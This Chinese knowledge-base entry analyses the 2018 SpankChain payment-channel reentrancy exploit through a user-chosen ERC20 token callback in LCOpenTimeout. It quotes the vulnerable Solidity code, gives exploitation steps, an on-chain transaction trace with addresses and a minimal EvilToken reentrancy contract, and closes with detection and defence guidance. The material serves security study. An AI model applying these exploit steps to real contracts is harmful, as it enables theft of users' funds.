---
id: blockchain-solidity-spankchain-payment-channel-lc-opentimeout-erc20-callback-reentrancy
title: SpankChain 支付通道 LCOpenTimeout 重入：ETH 用 transfer() 的 2300 gas 防住重入，但发起人自选 ERC20 的 token.transfer() 回调转发全部 gas 重入，delete 通道在转账之后，32 次转出 160 ETH
type: scenario
domain: blockchain
path: blockchain/solidity
technique: spankchain-lc-opentimeout-erc20-callback-reentrancy
tags:
- blockchain
- solidity
- reentrancy
- erc20
- callback
- payment-channel
- defi
- evm
- checks-effects-interactions
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1420
  verified_at: '2026-12-20T11:27:24+08:00'
  notes: 已对照原文与全部7张图核对：LCOpenTimeout/createChannel 源码、交易追踪（32 次×5 ETH、160 ETH 转出）与地址一致；未复现链上利用；修正 require 描述
url: /docs/blockchain/solidity/blockchain-solidity-spankchain-payment-channel-lc-opentimeout-erc20-callback-reentrancy/
draft: false
kb_aliases:
- SpankChain 重入
- LCOpenTimeout 重入
- 支付通道重入
- 恶意 token 回调重入
- ERC20 transfer 回调重入
- 用户可控 token 重入
- delete 通道状态后置
---

## 一句话结论

SpankChain 支付通道合约的 `LCOpenTimeout(bytes32 lcID)` 在超时撤回时先用 `transfer()` 把 ETH 退回发起人（只给 2300 gas，无法重入），随后才调用 `Channels[lcID].token.transfer(...)` 退回 ERC20——而这个 token 地址是创建通道时由发起人自选的合约，Solidity 对它默认转发全部剩余 gas；攻击者把自己的恶意合约同时当作通道发起人与 token，在 token 的 `transfer()` 回调里再次调用 LCOpenTimeout，此时 `delete Channels[lcID]` 还没执行，通道余额仍是旧值，于是每次重入都再转出 5 ETH，重入 32 次把 160 ETH 转到攻击者账户（含其注入的 5 ETH，净获利约 155 ETH）。

## 原理

- **漏洞函数**（原文带注释源码）：

  ```solidity
  function LCOpenTimeout(bytes32 lcID) public {
      require(msg.sender == Channels[lcID].partyAddresses[0] && Channels[lcID].isOpen == false); // 调用者须为通道发起人且通道未开启
      require(now > Channels[lcID].lcOpenTimeout);        // 已过通道开放超时时间
      if (Channels[lcID].initialDeposit[0] != 0) {        // 通道有 ETH 初始存款
          Channels[lcID].partyAddresses[0].transfer(Channels[lcID].ethBalances[0]);   // ETH 撤回：transfer 只有 2300 gas
      }
      if (Channels[lcID].initialDeposit[1] != 0) {        // 通道有 Token 初始存款
          require(Channels[lcID].token.transfer(Channels[lcID].partyAddresses[0], Channels[lcID].erc20Balances[0]),
              "CreateChannel: token transfer failure");   // 回调 + 全 gas：重入入口
      }
      emit DidCloseChannel(lcID, 0, Channels[lcID].ethBalances[0], Channels[lcID].erc20Balances[0], 0, 0);
      delete Channels[lcID];                              // 漏洞点：转账完成后才删除通道状态
  }
  ```

- **与 TheDAO 的差别（为什么 ETH 那条路重入不了）**：DAO 用 `call.value` 转发全部 gas 触发接收方 fallback；SpankChain 的 ETH 分支特意用 `transfer()`，只给接收方 2300 gas，fallback 里做不了写状态/再调用之类的复杂操作，因此 ETH 转账本身不能重入。
- **为什么 token 分支能重入**：`Channels[lcID].token` 是 `createChannel` 时由调用者传入的 `_token` 地址（`Channels[lcID].token = HumanStandardToken(_token)`），攻击者部署一个假的 ERC20；Solidity 对外部合约的函数调用默认转发全部剩余 gas（未写 `.gas(...)`），恶意 token 的 `transfer()` 里可以直接再次调用支付通道的 `LCOpenTimeout(lcID)`，不受 2300 gas 限制。
- **为什么每次都能再领 5 ETH**：状态清理 `delete Channels[lcID]` 在函数最后一行，重入发生在两次转账之间，`ethBalances[0]`、`initialDeposit`、`token` 都还没被清零；每次重入都重新通过入口校验（`msg.sender == partyAddresses[0] && isOpen == false`、`now > lcOpenTimeout`），再次 `transfer(5 ETH)` 并再次进入 token 回调，形成循环（受区块 gas 上限约束，原文链上共 32 次）。
- **攻击设置**：恶意合约通过 `createChannel` 以自己为 `partyAddresses[0]` 创建通道并转入 5 ETH（`lcID = 0xf403657e...`，`_token` 指向恶意 token，超时时间设为已过），然后调用 `LCOpenTimeout(lcID)`；`partyAddresses[0]` 是合约，所以每次 `transfer()` 的 5 ETH 回到恶意合约；代币分支进入恶意 token 的 `transfer()` 触发重入。原文交易追踪：5 ETH createChannel → 32 次 `transfer 5.0 ETH`（每次都由 token 回调重入触发）→ 恶意合约把累积的 160 ETH 转给攻击者 EOA。
- **为什么会发生**：本质是 Checks-Effects-Interactions 被违反（状态删除在外部调用之后），而“用 transfer() 防重入”的直觉只在原生 ETH 分支成立；一旦合约还会调用用户可控的外部合约（自定义 ERC20、ERC777 hooks、ERC721 回调等），全 gas 回调就会把重入窗口重新打开。

## 触发条件

- 目标为 SpankChain 这类支付通道合约（原文分析合约 `0xf91546835f756da0c10cfa0cda95b15577b84aa7`），`LCOpenTimeout` 对外可调。
- 攻击者可以调用 `createChannel` 创建自己的通道：`partyAddresses[0]` 填攻击者部署的合约（既能收 ETH 又能实现恶意 token）、`_token` 指向攻击者部署的 ERC20、转入 ETH（原文 5 ETH），并把 `lcOpenTimeout` 设到过去/已超时。
- 通道状态结构未加 `nonReentrant` 锁，`delete Channels[lcID]` 位于两笔转账之后；token 地址不受白名单限制。
- 通道合约里聚集了其他用户的 ETH/代币（原文合约余额远大于 5 ETH），重入才能在 32 次内取出 160 ETH；至少通道内有自己的 5 ETH + 他人资金。

## 利用步骤

1. 部署恶意合约：既作为通道发起人（`partyAddresses[0]`）接收 ETH，又作为恶意 ERC20 提供 `transfer(address to, uint amount)`；在 `transfer` 中用计数器限制次数并回调 `LCOpenTimeout(lcID)` 重入。
2. 以攻击者合约调用 `createChannel(lcID, [攻击者合约, 对方], [0,0], 0, <初始存款>, _token=攻击者 token, ...)` 并附带 5 ETH，设置 `openTimeout` 为已过期时间。
3. 调用 `LCOpenTimeout(lcID)`：`initialDeposit[0]!=0` → `partyAddresses[0].transfer(5 ETH)` 回到攻击者合约；`initialDeposit[1]!=0` → `token.transfer(...)` 进入恶意 token 的 `transfer()` → 回调里再次 `LCOpenTimeout(lcID)`，循环。
4. 每次重入再转出 5 ETH；原文链上共重入 32 次，通道合约共转出 32 × 5 = 160 ETH 到恶意合约（`0xc5918a927c4fb83fe99e30d6f66707f4b396900e`）。
5. 重入结束后最外层的 `delete Channels[lcID]` 才执行；恶意合约把 160 ETH 转给攻击者 EOA（`0xcf267ea3f1ebae3c29fea0a3253f94f3122c2199`）。
6. 原文给出的攻击交易：`0x21e9d20b57f6ae60dac23466c8395d47f42dc24628e5a31f224567a2b4effa88`（可在区块浏览器按上述地址对照调用栈）。

## PoC

无独立可运行 PoC（原文为链上交易追踪 + 合约源码注释，未给出攻击合约完整代码）。原文交易追踪的关键路径：

```text
createChannel(_lcID: 0xf403657e..., _partyAddresses: [0xc5918a927c4fb83e..., ...],
              _partyBalances: [0,0], _balance: [5000000000000000000, 1000000], _token: 0x...)
  └─ transfer 5.0 ETH to 0xc5918a927c4fb83e
LCOpenTimeout(_lcID → 0xf403657e...)
  ├─ transfer(to: 0xc5918a927c4fb83e, value: 5.0 ETH)        // ETH 分支 transfer()，2300 gas
  ├─ call → token.transfer → 回调 LCOpenTimeout(_lcID)        // 恶意 token 回调，全 gas 重入
  ├─ ...（同一交易内重复 32 次，每次 5.0 ETH）
  └─ transfer 160.0 ETH to 0xcf267ea3f1ebae3c29fea0a3253f94f3122c2199
```

攻击合约/恶意 token 示意（原文未给完整代码，按原理最小化）：

```solidity
interface IChannel { function LCOpenTimeout(bytes32 lcID) external; }

contract EvilToken {
    IChannel channel; bytes32 lcID; uint count;
    // 创建通道时把自己设为 partyAddresses[0] 与 _token
    function transfer(address to, uint amount) external returns (bool) {
        if (count < 32) { count++; channel.LCOpenTimeout(lcID); }  // 回调重入
        return true;
    }
    receive() external payable {}
}
```

## 变体与关联

- 变体：只要外部调用指向攻击者可控合约并转发全部 gas（自定义 ERC20/ERC777 `tokensReceived`、ERC721 `onERC721Received`、回调接口等），`transfer()`/`send()` 的 2300 gas 保护就形同虚设；攻击者可把恶意合约与 token 合二为一。
- 变体：把“先转账后 delete”换成任何“先外部调用后写状态”的顺序（先转账后清零、先转账后扣份额）都成立，不限于支付通道。
- 关联：[[blockchain-solidity-dao-splitdao-reentrancy-race-to-empty]]（TheDAO：`call.value` 全 gas 触发 fallback 重入，Race-To-Empty）、[[blockchain-solidity-reentrancy-withdraw-call-before-zero-drain]]（withdraw 先 call 后清零的通用复现，含 Bank/Attacker 式 Demo）、[[blockchain-solidity-cross-function-readonly-reentrancy-lock-bypass-stale-state]]（跨函数/只读重入）、[[blockchain-solidity-erc721-callback-prevowner-owner-mismatch-redeem]]（回调重入的另一实例）、[[blockchain-solidity-unchecked-send-call-return-value-state-advance-withdraw-drain]]（transfer/send/call 的 2300 gas 与失败语义）。
- 边界：需要合约允许通道发起人自选 token 地址且该路径在状态清理前被调用；若对 token 做白名单/校验、先 `delete` 再转账、加 `nonReentrant`/ReentrancyGuard，则失效；实际可提取金额受通道余额与 gas 上限约束。

## 检测与防御

- 检测：同一笔交易里 `LCOpenTimeout` 被同一发送方重复调用数十次（原文调用栈 32 层）；通道的 `_token` 指向新部署/未审计合约；短时间大量超时撤回；链上监控同一通道 `ethBalances` 被多次转出、合约余额骤降。
- 防御：严格 Checks-Effects-Interactions——先 `delete Channels[lcID]`/清零余额，再对外转账；加 OpenZeppelin `ReentrancyGuard`（`nonReentrant`）；token 地址使用白名单或合约白名单校验，不接受任意用户指定；对外部回调类调用限制 gas（`.gas(...)`）或改成 pull-payment（先记账，由用户自行提取）。
- 背景：原文为 2018-10 SpankChain 事件分析，项目方披露损失 160 多个 ETH 与部分 Token（约 4 万美元），成因与 2016 年 TheDAO 事件同属重入。
